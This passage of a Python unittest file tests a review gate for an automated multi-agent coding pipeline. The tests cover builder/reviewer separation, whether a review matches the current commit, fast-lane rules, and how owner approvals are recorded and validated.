        self.ok("check", "t", block, "pass", "--by", who, "--evidence", "read the checklist")

    def test_an_api_diff_without_a_security_line_is_refused(self):
        self.api_diff()
        r = self.gate()
        self.assertEqual(r.returncode, 1, r.stdout)
        self.assertIn("SECURITY: missing", r.stdout.splitlines())
        self.assertNotIn("CONTRACT CHECK: missing", r.stdout)

    def test_it_passes_once_the_reviewer_files_the_line(self):
        self.api_diff()
        self.line("SECURITY")
        r = self.gate()
        self.assertEqual(r.returncode, 0, r.stdout)
        self.assertIn("SECURITY: pass (by t Reviewer)", r.stdout.splitlines())

    def test_api_and_ui_need_both_lines(self):
        self.api_diff(ui=True)
        self.line("SECURITY")
        r = self.gate()
        self.assertEqual(r.returncode, 1, r.stdout)
        self.assertIn("CONTRACT CHECK: missing", r.stdout.splitlines())
        self.line("CONTRACT CHECK")
        self.assertEqual(self.gate().returncode, 0)

    def test_the_builder_cannot_pass_either_block(self):
        self.api_diff(ui=True)
        self.ok("todo", "builder", "t", "t Task Manager")
        self.line("SECURITY", "t Task Manager")
        self.line("CONTRACT CHECK", "t Task Manager")
        r = self.gate()
        self.assertEqual(r.returncode, 1, r.stdout)
        self.assertIn("SECURITY: pass by the builder (t Task Manager), not accepted", r.stdout.splitlines())
        self.assertIn("CONTRACT CHECK: pass by the builder (t Task Manager), not accepted", r.stdout.splitlines())

    def test_a_line_needs_a_launched_reviewer(self):
        self.api_diff()
        os.remove(os.path.join(self.git("rev-parse", "--path-format=absolute", "--git-common-dir").strip(),
                               "agent_launches.jsonl"))
        self.line("SECURITY")
        r = self.gate()
        self.assertEqual(r.returncode, 1, r.stdout)
        self.assertIn("SECURITY: no reviewer launched by the main manager for t, not accepted", r.stdout.splitlines())

    def test_a_pass_at_an_older_commit_is_not_accepted_at_the_head(self):
        self.api_diff(ui=True)
        self.line("SECURITY")
        self.line("CONTRACT CHECK")
        self.commit_push({"apps/api/users.ts": "b()\n"})
        self.passes("DIFF SCAN", "BUILD", "RELATED TESTS")
        self.ok("check", "t", "PR REVIEW", "pass", "--by", "t Reviewer", "--evidence", "read it")
        r = self.gate()
        self.assertEqual(r.returncode, 1, r.stdout)
        for b in ("SECURITY", "CONTRACT CHECK"):
            self.assertTrue([l for l in r.stdout.splitlines()
                             if re.match(r"^%s: pass at \w+, not at the head \w+, not accepted$" % b, l)], r.stdout)

    def test_the_block_names_are_known_to_check_and_todo_checks(self):
        for b in ("SECURITY", "CONTRACT CHECK"):
            self.ok("check", "t", b, "pass", "--by", "t Reviewer", "--evidence", "x")
            self.ok("todo", "checks", "t", b)


@only_own
class TestTextOnlyGate(TestGate):
    """text-only-no-reviewer: a fast-lane change of user text in an API file passes on the main manager's own PR REVIEW
    (rows G of the edge table)."""

    SRC = "export const x = [{ n: 1, action: '%s' }];\n"

    def case(self, old="Order page: pick the other shelf",
             new="Order page: pick the shelf the box went to, if there is one", builder="t Deputy",
             by="auto-pipeline Manager"):
        self.commit_push({"agent_repo.conf": "api_paths=apps/api/**\n", "apps/api/issues.ts": self.SRC % old})
        self.git("tag", "-f", "base")
        self.commit_push({"apps/api/issues.ts": self.SRC % new})
        os.remove(os.path.join(self.git("rev-parse", "--path-format=absolute", "--git-common-dir").strip(),
                               "agent_launches.jsonl"))       # no reviewer was launched
        self.ok("todo", "builder", "t", builder)
        if builder == "t Deputy":
            deputy_launched(self.repo.dir, "t")
        self.passes("DIFF SCAN", "BUILD", "RELATED TESTS")
        self.ok("check", "t", "PR REVIEW", "pass", "--by", by, "--evidence", "read old and new text")

    def refused_with(self, line, *extra):
        r = self.gate(*extra)
        self.assertEqual(r.returncode, 1, r.stdout + r.stderr)
        self.assertIn(line, r.stdout.splitlines())

    def test_a_text_change_passes_on_the_managers_review(self):
        self.case()
        r = self.gate()
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertEqual(r.stdout.splitlines()[-1], "GATE PASS t")

    def test_a_stored_word_is_not_a_text(self):
        self.case(old="cash_book", new="bank_book")
        self.refused_with("SECURITY: missing")

    def test_the_builder_cannot_review_a_text_change(self):
        self.case(by="t Deputy")
        self.refused_with("PR REVIEW: pass by the builder (t Deputy), not accepted")

    def test_a_task_managers_text_change_needs_a_launched_reviewer(self):
        self.case(builder="t Task Manager")
        self.refused_with("PR REVIEW: pass by the main manager (auto-pipeline Manager), not accepted: a launched "
                          "reviewer files it")

    def test_a_block_the_brief_names_stays(self):
        self.case()
        self.ok("todo", "checks", "t", "SECURITY")
        self.refused_with("SECURITY: missing")


@only_own
class TestFastLaneGate(TestGate):
    """fast-lane-simple: a fast-lane task takes the main manager's own PR REVIEW and no FLOW or UI CHECK."""
    PLAN = "FLOW CHECK,UI CHECK"

    def launches_file(self):
        return os.path.join(self.git("rev-parse", "--path-format=absolute", "--git-common-dir").strip(),
                            "agent_launches.jsonl")

    def setUp(self):
        super().setUp()
        os.remove(self.launches_file())                      # no reviewer or check deputy was launched
        self.passes("DIFF SCAN", "BUILD", "RELATED TESTS")

    def fast_lane(self):
        self.ok("todo", "builder", "t", "t Deputy")
        deputy_launched(self.repo.dir, "t")                  # the guard saw a fast-lane deputy launched for t

    def review(self, by):
        self.ok("check", "t", "PR REVIEW", "pass", "--by", by, "--evidence", "read the diff")

    def test_launch_line_prune_a_lost_launch_line_does_not_flip_the_lane(self):
        """The todo line has no builder and agent_state.txt has no LAUNCH line: the guard's durable record of the
        main manager's fast-lane deputy launch still makes the task fast lane."""
        deputy_launched(self.repo.dir, "t")
        self.review("auto-pipeline Manager")
        r = self.gate("--checks", self.PLAN)
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertNotIn("UI CHECK: missing", r.stdout)

    def test_launch_line_prune_a_deputy_launch_line_is_a_builder(self):
        deputy_launched(self.repo.dir, "t")
        with open(os.path.join(self.repo.dir, "agent_state.txt"), "a") as fh:
            fh.write("LAUNCH a1: deputy | task t | t Deputy | since 2026-11-25 12:00 | pid 1 | by main\n")
        self.review("t Deputy")
        r = self.gate("--checks", self.PLAN)
        self.assertEqual(r.returncode, 1, r.stdout)
        self.assertIn("PR REVIEW: pass by the builder (t Deputy), not accepted", r.stdout.splitlines())

    def test_main_manager_review_passes_a_fast_lane_task_with_no_flow_or_ui_check(self):
        self.fast_lane()
        self.review("auto-pipeline Manager")
        r = self.gate("--checks", self.PLAN)
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertEqual(r.stdout.splitlines()[-1], "GATE PASS t")
        self.assertNotIn("FLOW CHECK: missing", r.stdout)
        self.assertNotIn("UI CHECK: missing", r.stdout)

    def test_the_same_lines_on_a_full_lane_task_are_refused(self):
        self.ok("todo", "builder", "t", "t Task Manager")
        self.review("auto-pipeline Manager")
        r = self.gate("--checks", self.PLAN)
        self.assertEqual(r.returncode, 1, r.stdout)
        lines = r.stdout.splitlines()
        self.assertIn("PR REVIEW: pass by the main manager (auto-pipeline Manager), not accepted: a launched "
                      "reviewer files it", lines)
        self.assertIn("FLOW CHECK: missing", lines)
        self.assertIn("UI CHECK: missing", lines)

    def test_a_fast_lane_pr_review_by_someone_else_still_needs_a_launched_reviewer(self):
        self.fast_lane()
        self.review("t Reviewer")
        r = self.gate()
        self.assertEqual(r.returncode, 1, r.stdout)
        self.assertIn("PR REVIEW: no reviewer launched by the main manager for t, not accepted", r.stdout.splitlines())

    def test_a_task_manager_is_not_the_main_manager(self):
        self.fast_lane()
        self.review("t Task Manager")
        self.assertEqual(self.gate().returncode, 1)

    def test_the_deputy_cannot_review_its_own_work(self):
        self.fast_lane()
        self.review("t Deputy")
        r = self.gate()
        self.assertEqual(r.returncode, 1, r.stdout)
        self.assertIn("PR REVIEW: pass by the builder (t Deputy), not accepted", r.stdout.splitlines())

    def test_core_review_stays_for_a_fast_lane_task(self):
        self.fast_lane()
        self.review("auto-pipeline Manager")
        r = self.gate("--checks", "CORE REVIEW")
        self.assertEqual(r.returncode, 1, r.stdout)
        self.assertIn("CORE REVIEW: missing", r.stdout.splitlines())

    def test_a_fast_lane_core_review_needs_a_launched_reviewer_that_files_it(self):
        self.fast_lane()
        self.review("auto-pipeline Manager")
        with open(self.launches_file()) as fh:
            deputy_only = fh.read()
        by_main = "CORE REVIEW: pass by the main manager (auto-pipeline Manager), not accepted: " \
                  "a launched reviewer files it"
        none = "CORE REVIEW: no reviewer launched by the main manager for t, not accepted"
        for name, blocks, by, want in (
                ("no reviewer, by the Manager", False, "auto-pipeline Manager", by_main),
                ("no reviewer, by a reviewer", False, "t Review", none),
                ("only an unnamed spec-review launch, by the Manager", None, "auto-pipeline Manager", by_main),
                ("a CORE REVIEW launch, by the reviewer", ["CORE REVIEW"], "t Review", "CORE REVIEW: pass (by t Review)")):
            with self.subTest(name):
                with open(self.launches_file(), "w") as fh:
                    fh.write(deputy_only)
                    if blocks is not False:
                        rec = {"task": "t", "type": "reviewer", "by": "main", "at": minute()}
                        if blocks:
                            rec["blocks"] = blocks
                        fh.write(json.dumps(rec) + "\n")
                self.ok("check", "t", "CORE REVIEW", "pass", "--by", by, "--evidence", "read the core")
                r = self.gate("--checks", "CORE REVIEW")
                lines = r.stdout.splitlines()
                self.assertIn(want, lines)
                self.assertEqual(r.returncode, 0 if want.startswith("CORE REVIEW: pass (") else 1, r.stdout)

    def test_a_gate_change_is_never_fast_lane(self):
        # gate-self-check example 1: the branch touches the gate; the main manager's own review is not enough
        self.commit_push({"bin/agent_checks.py": "# a gate change\n"})
        self.passes("DIFF SCAN", "BUILD", "RELATED TESTS")
        self.fast_lane()
        self.review("auto-pipeline Manager")
        r = self.gate()
        self.assertEqual(r.returncode, 1, r.stdout)
        self.assertIn("PR REVIEW: a gate change needs a launched reviewer", r.stdout.splitlines())
        self.assertIn("CORE REVIEW: missing", r.stdout.splitlines())

    def test_a_guard_or_promote_change_is_a_gate_change_too(self):
        for path in ("bin/agent-guard.sh", "bin/agent_promote.py"):
            with self.subTest(path=path):
                self.commit_push({path: "# change %s\n" % path})
                self.fast_lane()
                self.review("auto-pipeline Manager")
                r = self.gate()
                self.assertIn("PR REVIEW: a gate change needs a launched reviewer", r.stdout.splitlines())

    def test_a_gate_change_with_a_launched_reviewer_and_core_review_passes(self):
        self.commit_push({"bin/agent_checks.py": "# a gate change\n"})
        self.passes("DIFF SCAN", "BUILD", "RELATED TESTS")
        main_launched(self.repo.dir, "t")
        self.ok("check", "t", "PR REVIEW", "pass", "--by", "t Reviewer", "--evidence", "read the diff")
        self.ok("check", "t", "CORE REVIEW", "pass", "--by", "t Core Reviewer", "--evidence", "read the core")
        r = self.gate()
        self.assertEqual(r.returncode, 0, r.stdout)

    def test_a_gate_change_review_by_the_main_manager_does_not_count_even_with_a_launch(self):
        self.commit_push({"bin/agent_checks.py": "# a gate change\n"})
        self.passes("DIFF SCAN", "BUILD", "RELATED TESTS")
        main_launched(self.repo.dir, "t")
        self.review("auto-pipeline Manager")
        self.ok("check", "t", "CORE REVIEW", "pass", "--by", "t Core Reviewer", "--evidence", "read the core")
        r = self.gate()
        self.assertEqual(r.returncode, 1, r.stdout)
        self.assertIn("PR REVIEW: a gate change needs a launched reviewer", r.stdout.splitlines())

    def test_a_deputy_name_without_a_launch_record_is_full_lane(self):
        # gate-self-check example 3: a Helper built it; the todo builder name alone decides nothing
        self.ok("todo", "builder", "t", "t Deputy")
        self.review("auto-pipeline Manager")
        r = self.gate("--checks", self.PLAN)
        self.assertEqual(r.returncode, 1, r.stdout)
        lines = r.stdout.splitlines()
        self.assertIn("PR REVIEW: pass by the main manager (auto-pipeline Manager), not accepted: a launched "
                      "reviewer files it", lines)
        self.assertIn("FLOW CHECK: missing", lines)

    def test_a_deputy_record_by_someone_other_than_the_main_manager_is_not_fast_lane(self):
        self.ok("todo", "builder", "t", "t Deputy")
        deputy_launched(self.repo.dir, "t", by="t Task Manager")
        self.review("auto-pipeline Manager")
        r = self.gate()
        self.assertEqual(r.returncode, 1, r.stdout)

    def test_a_deputy_record_for_another_task_is_not_fast_lane(self):
        self.ok("todo", "builder", "t", "t Deputy")
        deputy_launched(self.repo.dir, "other")
        self.review("auto-pipeline Manager")
        self.assertEqual(self.gate().returncode, 1)

    def test_a_task_the_main_manager_built_refuses_its_own_tool_blocks(self):
        # gate-self-check example 4 (rule 4)
        self.ok("todo", "builder", "t", "main")
        main_launched(self.repo.dir, "t")
        self.ok("check", "t", "DIFF SCAN", "pass", "--by", "auto-pipeline Manager", "--evidence", OKF)
        self.ok("check", "t", "PR REVIEW", "pass", "--by", "t Reviewer", "--evidence", "read it")
        r = self.gate()
        self.assertEqual(r.returncode, 1, r.stdout)
        self.assertIn("DIFF SCAN: pass by the builder (auto-pipeline Manager), not accepted", r.stdout.splitlines())

    def test_a_task_the_main_manager_built_refuses_its_own_db_check(self):
        self.ok("todo", "builder", "t", "main")
        main_launched(self.repo.dir, "t")
        self.ok("check", "t", "DB CHECK", "pass", "--by", "auto-pipeline Manager", "--evidence", OKF)
        r = self.gate("--checks", "DB CHECK")
        self.assertEqual(r.returncode, 1, r.stdout)
        self.assertIn("DB CHECK: pass by the builder (auto-pipeline Manager), not accepted", r.stdout.splitlines())

    def test_a_repo_manager_builder_counts_as_the_main_manager(self):
        self.ok("todo", "builder", "t", "auto-pipeline Manager")
        main_launched(self.repo.dir, "t")
        self.ok("check", "t", "DIFF SCAN", "pass", "--by", "auto-pipeline Manager", "--evidence", OKF)
        r = self.gate()
        self.assertEqual(r.returncode, 1, r.stdout)
        self.assertIn("DIFF SCAN: pass by the builder (auto-pipeline Manager), not accepted", r.stdout.splitlines())

    def test_a_model_floor_change_is_a_gate_change(self):
        self.commit_push({"bin/agent_model.py": "# change\n"})
        self.fast_lane()
        self.review("auto-pipeline Manager")
        r = self.gate()
        self.assertIn("PR REVIEW: a gate change needs a launched reviewer", r.stdout.splitlines())

    def test_main_built_blocks_keeps_the_fallback_blocks_when_the_block_table_does_not_import(self):
        import importlib
        sys.path.insert(0, os.path.join(os.path.dirname(HERE), "bin"))
        import agent_checks
        importlib.reload(agent_checks)
        saved = sys.modules.get("agent_blocks")
        sys.modules["agent_blocks"] = None  # import raises ImportError
        try:
            blocks = agent_checks.main_built_blocks()
        finally:
            if saved is None:
                sys.modules.pop("agent_blocks", None)
            else:
                sys.modules["agent_blocks"] = saved
        for b in ("DB CHECK", "DATA CHECK", "REAL DATA COUNT"):
            self.assertIn(b, blocks)
        self.assertNotIn("OWNER SIGN", blocks)

    def test_an_owner_order_change_is_a_gate_change(self):
        self.commit_push({"bin/agent-owner-order.sh": "# change\n"})
        self.fast_lane()
        self.review("auto-pipeline Manager")
        r = self.gate()
        self.assertIn("PR REVIEW: a gate change needs a launched reviewer", r.stdout.splitlines())

    def test_a_task_the_main_manager_built_needs_a_launched_reviewer_not_its_own_review(self):
        self.ok("todo", "builder", "t", "main")
        main_launched(self.repo.dir, "t")
        self.review("auto-pipeline Manager")
        r = self.gate()
        self.assertEqual(r.returncode, 1, r.stdout)
        self.assertIn("PR REVIEW: pass by the builder (auto-pipeline Manager), not accepted", r.stdout.splitlines())

    def test_a_task_the_main_manager_built_passes_with_blocks_from_others(self):
        self.ok("todo", "builder", "t", "main")
        main_launched(self.repo.dir, "t")
        self.ok("check", "t", "PR REVIEW", "pass", "--by", "t Reviewer", "--evidence", "read it")
        r = self.gate()
        self.assertEqual(r.returncode, 0, r.stdout)


class TestF3Commits(TestGate):
    def head(self):
        return self.git("rev-parse", "HEAD").strip()

    def review(self):
        self.passes("DIFF SCAN", "BUILD", "RELATED TESTS")
        self.ok("check", "t", "PR REVIEW", "pass", "--by", "t Reviewer", "--evidence", "read it")

    def test_the_line_records_the_commit(self):
        self.review()
        last = [l for l in self.state().splitlines() if l.startswith("CHECK t PR REVIEW")][-1]
        self.assertIn("| at %s |" % self.head()[:12], last)

    def test_a_pass_on_an_older_commit_is_refused(self):
        self.review()
        self.commit_push({"app.js": "z()\n"})
        self.passes("DIFF SCAN", "BUILD", "RELATED TESTS")
        r = self.gate()
        self.assertEqual(r.returncode, 1, r.stdout)
        self.assertTrue([l for l in r.stdout.splitlines()
                         if re.match(r"^PR REVIEW: pass at \w+, not at the head \w+, not accepted$", l)], r.stdout)

    def test_a_later_merge_of_the_base_is_fine(self):
        self.review()
        self.git("checkout", "-q", "-b", "trunk", "base")
        self.commit_push({"other.js": "o()\n"})
        self.git("checkout", "-q", "feat")
        self.git("merge", "-q", "--no-ff", "-m", "Merge trunk into feat", "trunk")
        self.git("push", "-q", "origin", "feat")
        r = self.af("checks", "gate", "t", "--dir", self.repo.dir, "--base", "origin/trunk")
        self.assertEqual(r.returncode, 0, r.stdout)

    def test_dir_must_be_on_the_branch(self):
        self.review()
        self.commit_push({"app.js": "w()\n"}, push=False)                  # --dir is ahead of origin/feat
        r = self.gate("--branch", "feat")
        self.assertEqual(r.returncode, 1, r.stdout)
        self.assertIn("GATE REFUSED t: --dir is not on origin/feat", r.stdout)

    def test_a_line_without_a_commit_is_not_accepted(self):
        self.passes("DIFF SCAN", "BUILD", "RELATED TESTS")
        with open(os.path.join(self.repo.dir, "agent_state.txt"), "a") as fh:     # appended by hand, no `at`
            fh.write("CHECK t PR REVIEW: pass | by t Reviewer | read it | %s\n" % minute(60))
        r = self.gate()
        self.assertEqual(r.returncode, 1, r.stdout)
        self.assertIn("PR REVIEW: pass with no commit, not accepted", r.stdout.splitlines())

    def test_a_review_dated_before_the_task_opened_is_not_accepted(self):
        # the time rule no longer drops a line that names a commit (owner 2026-11-27), but a review still needs a
        # reviewer launched by the main manager after the task opened, so an old review never passes by itself
        self.passes("DIFF SCAN", "BUILD", "RELATED TESTS")
        with open(os.path.join(self.repo.dir, "agent_state.txt"), "a") as fh:
            fh.write("CHECK t PR REVIEW: pass | by t Reviewer | at %s | read it | 2001-01-01 00:00\n" % self.head()[:12])
        r = self.gate()
        self.assertEqual(r.returncode, 1, r.stdout)
        self.assertNotIn("PR REVIEW: pass (by t Reviewer)", r.stdout.splitlines())


@only_own
class TestF5Tie(TestGate):
    def test_same_minute_fail_wins(self):
        self.passes("DIFF SCAN", "BUILD", "RELATED TESTS")
        env = {"AGENT_FAKE_NOW": minute()}
        self.ok("check", "t", "PR REVIEW", "fail", "--by", "t Reviewer", "--evidence", "broken", env=env)
        self.ok("check", "t", "PR REVIEW", "pass", "--by", "t Reviewer", "--evidence", OKF, env=env)
        self.assertEqual(self.gate().returncode, 1)


@only_own
class TestF11Removals(TestGate):
    def setUp(self):
        super().setUp()
        self.repo.write_bin_script("agent-owner-order.sh", "#!/usr/bin/env bash\necho verified\nexit 0\n")

    def test_a_verified_removal_is_subtracted_by_the_gate(self):
        r = self.af("todo", "checks", "t", "--remove", "RELATED TESTS", "--owner-quote", "the related tests can wait",
                    "--means", "leave out RELATED TESTS for t")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.passes("DIFF SCAN", "BUILD")
        self.ok("check", "t", "PR REVIEW", "pass", "--by", "t Reviewer", "--evidence", "read it")
        r = self.gate()
        self.assertEqual(r.returncode, 0, r.stdout)

    def test_brief_blocks_survive_drop_and_add(self):
        self.ok("todo", "add", "t2", "small", "x", "10", "--checks", "EXAMPLES TEST")
        self.ok("todo", "drop", "t2", "started again")
        self.ok("todo", "add", "t2", "small", "x", "10")
        main_launched(self.repo.dir, "t2")
        for b in ("DIFF SCAN", "BUILD", "RELATED TESTS"):
            self.ok("check", "t2", b, "pass", "--by", "tm", "--evidence", OKF)
        self.ok("check", "t2", "PR REVIEW", "pass", "--by", "t2 Reviewer", "--evidence", OKF)
        r = self.af("checks", "gate", "t2", "--dir", self.repo.dir, "--base", "base")
        self.assertEqual(r.returncode, 1, r.stdout)
        self.assertIn("EXAMPLES TEST: missing", r.stdout.splitlines())


@only_own
class TestA1AnotherCheckout(TestGate):
    """The reviewer's shell sits in the main checkout (the working branch); the task is in its own worktree."""

    def setUp(self):
        super().setUp()
        self.wt = os.path.join(self.repo.base, "task_wt")
        self.git("worktree", "add", "-q", "-b", "feat2", self.wt, "feat")
        self.commit_push({"app.js": "w()\n"}, cwd=self.wt)
        self.head = self.git("rev-parse", "HEAD", cwd=self.wt).strip()
        self.git("checkout", "-q", "base")                       # the main checkout is elsewhere

    def gate_wt(self):
        return self.af("checks", "gate", "t", "--dir", self.wt, "--base", "base", "--branch", "feat2")

    def lines_from_the_main_checkout(self, *extra):
        for b in ("DIFF SCAN", "BUILD", "RELATED TESTS"):
            self.ok("check", "t", b, "pass", "--by", "tm", "--evidence", OKF, *extra)
        self.ok("check", "t", "PR REVIEW", "pass", "--by", "t Review", "--evidence", "read it", *extra)

    def test_without_commit_it_is_refused_and_names_both(self):
        self.lines_from_the_main_checkout()
        r = self.gate_wt()
        self.assertEqual(r.returncode, 1, r.stdout)
        base = self.git("rev-parse", "HEAD").strip()
        # section 50 G9: the main checkout's commit is not one of this branch's commits; both commits named (A1)
        self.assertIn("PR REVIEW: pass at %s, not a commit of this branch (head %s), not accepted"
                      % (base[:12], self.head[:12]), r.stdout.splitlines())

    def test_with_commit_it_passes(self):
        self.lines_from_the_main_checkout("--commit", self.head)
        r = self.gate_wt()
        self.assertEqual(r.returncode, 0, r.stdout)


@only_own
class TestG9(Gate):
    def test_old_passes_do_not_carry_to_a_new_instance(self):
        self.all_pass_but()
        self.ok("check", "t", "OWNER SIGN", "pass", "--by", "owner", "--owner-quote", "yes sign it", "--means", "sign t")
        self.ok("todo", "done", "t", "--work", "5", "--type", "script", "--lane", "fast")
        self.ok("todo", "add", "t", "small", "another change", "10", "--checks", "PR REVIEW")
        main_launched(self.repo.dir, "t")
        self.git("checkout", "-q", "-b", "other", "base")
        self.commit_push({"app.js": "unrelated()\n"})
        self.ok("check", "t", "PR REVIEW", "pass", "--by", "t Review", "--evidence", "read it")   # only a new review
        r = self.af("checks", "gate", "t", "--dir", self.repo.dir, "--base", "base")
        self.assertEqual(r.returncode, 1, r.stdout)
        for block in ("DIFF SCAN", "BUILD", "RELATED TESTS"):
            with self.subTest(block=block):
                self.assertNotIn("%s: pass" % block, r.stdout)

    def old_line(self, block, at):
        line = [l for l in open(os.path.join(self.repo.dir, "agent_todo.txt")) if l.startswith("t | ")][0]
        opened = line.split("opened ")[1][:16]
        t0 = time.mktime(time.strptime(opened, "%Y-%m-%d %H:%M"))
        before = time.strftime("%Y-%m-%d %H:%M", time.localtime(t0 - 60))
        with open(os.path.join(self.repo.dir, "agent_state.txt"), "a") as fh:
            fh.write("CHECK t %s: pass | by t Review | %s| ok | %s\n" % (block, ("at %s " % at) if at else "", before))

    def test_a_line_before_the_task_opened_at_a_commit_of_the_branch_counts(self):
        # owner 2026-11-27: the git history decides, not the time alone; a restart re-opens the todo line
        self.passes("DIFF SCAN", "RELATED TESTS")
        self.old_line("BUILD", self.head()[:12])
        r = self.gate()
        self.assertIn("BUILD: pass (by t Review)", r.stdout.splitlines())

    def test_a_line_before_the_task_opened_at_no_commit_is_ignored(self):
        self.passes("DIFF SCAN", "RELATED TESTS")
        self.old_line("BUILD", "")
        r = self.gate()
        self.assertEqual(r.returncode, 1, r.stdout)
        self.assertIn("BUILD: missing", r.stdout.splitlines())

    def test_an_owner_sign_before_the_task_opened_is_still_ignored(self):
        self.all_pass_but()
        self.old_line("OWNER SIGN", self.head()[:12])
        r = self.af("checks", "gate", "t", "--dir", self.repo.dir, "--base", "base", "--checks", "OWNER SIGN")
        self.assertIn("OWNER SIGN: missing", r.stdout.splitlines())


@only_own
class TestG11Removals(Gate):
    def test_no_means_is_refused(self):
        for block, words in (("BUILD", "no need to worry about the build server today"),
                             ("CORE REVIEW", "the review went fine yesterday, ship it without the banner"),
                             ("FLOW CHECK", "the flow on the screen looks good, no need to change it")):
            with self.subTest(block=block):
                r = self.af("todo", "checks", "t", "--remove", block, "--owner-quote", words)
                self.assertEqual(r.returncode, 1, r.stdout)
                self.assertIn("--means", r.stdout + r.stderr)
                self.assertNotIn("type exactly", r.stdout + r.stderr)

    def test_no_fixed_sentence(self):
        # approval-design (section 53 A1): the main manager reads his words; the tool verifies and stores them
        for block, words in (("BUILD", "the build can be skipped for this one"), ("RELATED TESTS", "skip the tests, only a typo")):
            with self.subTest(words=words):
                r = self.af("todo", "checks", "t", "--remove", block, "--owner-quote", words,
                            "--means", "leave out %s for t" % block)
                self.assertEqual(r.returncode, 0, r.stdout + r.stderr)

    def test_bad_values_are_refused(self):
        for extra in (("--means", "leave out BUILD\nfor t"), ("--means", "leave out BUILD | for t"), ("--means", "  "),
                      ("--means", "leave out BUILD for t", "--question", "1. skip it?\nA. yes"),
                      ("--means", "leave out BUILD for t", "--question", "1. skip it? | A. yes")):
            with self.subTest(extra=extra):
                r = self.af("todo", "checks", "t", "--remove", "BUILD", "--owner-quote", "the build can be skipped",
                            *extra)
                self.assertEqual(r.returncode, 1, r.stdout)
        self.assertNotIn("removed BUILD", self.repo.read("agent_todo.txt"))


@only_own
class TestG15Refusal(Gate):
    def test_an_unclean_merge_says_so(self):
        self.all_pass_but()
        self.git("checkout", "-q", "-b", "trunk", "base")
        self.commit_push({"other.js": "o()\n"})
        self.git("checkout", "-q", "feat")
        self.git("merge", "-q", "--no-ff", "--no-commit", "trunk")
        self.write({"app.js": "y()\nextra()\n"})
        self.git("add", "app.js")
        self.git("commit", "-q", "-m", "Merge trunk into feat")
        self.git("push", "-q", "origin", "feat")
        r = self.af("checks", "gate", "t", "--dir", self.repo.dir, "--base", "origin/trunk")
        self.assertTrue([l for l in r.stdout.splitlines()
                         if l.startswith("PR REVIEW: the merge after the review changed code (")
                         and l.endswith("): review the new head")], r.stdout)


def rule(start, end):
    text = read("PRINCIPLES.md")
    return text[text.index(start):text.index(end)]


@only_own
class TestF2CoreReviewIsNoBuildersJob(TestGate):
    def test_a_core_review_by_the_task_manager_is_refused(self):
        self.passes("DIFF SCAN", "BUILD", "RELATED TESTS")
        self.ok("check", "t", "PR REVIEW", "pass", "--by", "t Reviewer", "--evidence", "read it")
        self.ok("check", "t", "CORE REVIEW", "pass", "--by", "t Task Manager", "--evidence", "read it")
        sys.path.insert(0, BIN)
        import agent_checks
        self.assertIn("CORE REVIEW", agent_checks.BUILDER_BLOCKS)
        r = self.gate()
        if "CORE REVIEW" in r.stdout:
            self.assertIn("CORE REVIEW: pass by the builder (t Task Manager), not accepted", r.stdout.splitlines())



# ---------------------------------------------------------------- approval-design (requirements/check-blocks.md section 53 A)

LOGGED = ("#!/usr/bin/env bash\nprintf '%%s\\n' \"$@\" >> %s\necho '-- end'  >> %s\n"
          "echo 'OWNER ORDER verified ~/.claude/projects/-r/s1.jsonl 2026-11-26 08:40'\n"
          "echo 'match: \"the words\"'\nprev=; for a in \"$@\"; do [ \"$prev\" = --question ] && echo \"canonical: $a\"; prev=\"$a\"; done\n"
          "exit 0\n")


@only_own
class ApprovalCase(TestGate):
    def setUp(self):
        super().setUp()
        self.log = os.path.join(self.repo.base, "verify.log")
        self.repo.write_bin_script("agent-owner-order.sh", LOGGED % (self.log, self.log))

    def calls(self):
        """The argument lists of every verify call so far."""
        if not os.path.exists(self.log):
            return []
        with open(self.log) as fh:
            parts = fh.read().split("-- end\n")
        return [p.rstrip("\n").split("\n") for p in parts if p.strip()]

    def words(self):
        gd = self.git("rev-parse", "--path-format=absolute", "--git-common-dir").strip()
        path = os.path.join(gd, "agent_owner_words.json")
        if not os.path.exists(path):
            return {}
        with open(path) as fh:
            return json.load(fh)

    def add_p(self, *extra):
        return self.af("todo", "add", "p", "small", "publish it", "10", "--target", "production", *extra)


@only_own
class TestApprovalRecords(ApprovalCase):
    def test_a3_target_production_needs_means(self):
        r = self.add_p("--owner-quote", "2. need to publish direct after done")
        self.assertEqual(r.returncode, 1, r.stdout + r.stderr)
        self.assertIn("--means", r.stdout + r.stderr)
        self.assertNotIn("type exactly", r.stdout + r.stderr)
        self.assertNotIn("p | ", self.todo())
        self.assertNotIn("p", self.words())

    def test_a6_his_words_and_the_means_are_stored(self):
        r = self.add_p("--owner-quote", "2. need to publish direct after done", "--means", "publish task 2 (p) to production")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        rec = self.words()["p"]["publish"]
        self.assertEqual(rec["quote"], "2. need to publish direct after done")
        self.assertEqual(rec["means"], "publish task 2 (p) to production")
        self.assertEqual(rec["typed"], "2026-11-26 08:40")
        self.assertIs(rec["verified"], True)
        self.assertNotIn("question", rec)
        self.assertIn("target production", self.fields("p"))

    def test_a4_a_short_answer_goes_to_verify_with_its_question(self):
        q = "1. Publish p (the export total) straight to production? A. yes B. no"
        r = self.add_p("--owner-quote", "1A", "--question", q, "--means", "publish p to production")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        args = self.calls()[-1]
        self.assertEqual(args[0], "verify")
        self.assertEqual(args[args.index("--quote") + 1], "1A")
        self.assertEqual(args[args.index("--question") + 1], q)
        self.assertEqual(self.words()["p"]["publish"]["question"], q)

    def test_a3_means_and_question_belong_to_an_owner_quote(self):
        for extra in (("--means", "publish p to production"), ("--question", "1. publish p? A. yes")):
            with self.subTest(extra=extra):
                r = self.af("todo", "add", "w", "small", "x", "10", *extra)
                self.assertEqual(r.returncode, 1, r.stdout + r.stderr)
                self.assertNotIn("w | ", self.todo())
        r = self.af("check", "t", "BUILD", "pass", "--by", "tm", "--evidence", OKF, "--means", "x")
        self.assertEqual(r.returncode, 1, r.stdout + r.stderr)

    def test_a3_bad_values_are_refused(self):
        for extra in (("--means", "publish p\nto production"), ("--means", "publish p | to production"),
                      ("--means", "   "), ("--means", "publish p", "--question", "1. ok?\nA. yes"),
                      ("--means", "publish p", "--question", "1. ok? | A. yes")):
            with self.subTest(extra=extra):
                r = self.add_p("--owner-quote", "2. need to publish direct after done", *extra)
                self.assertEqual(r.returncode, 1, r.stdout + r.stderr)
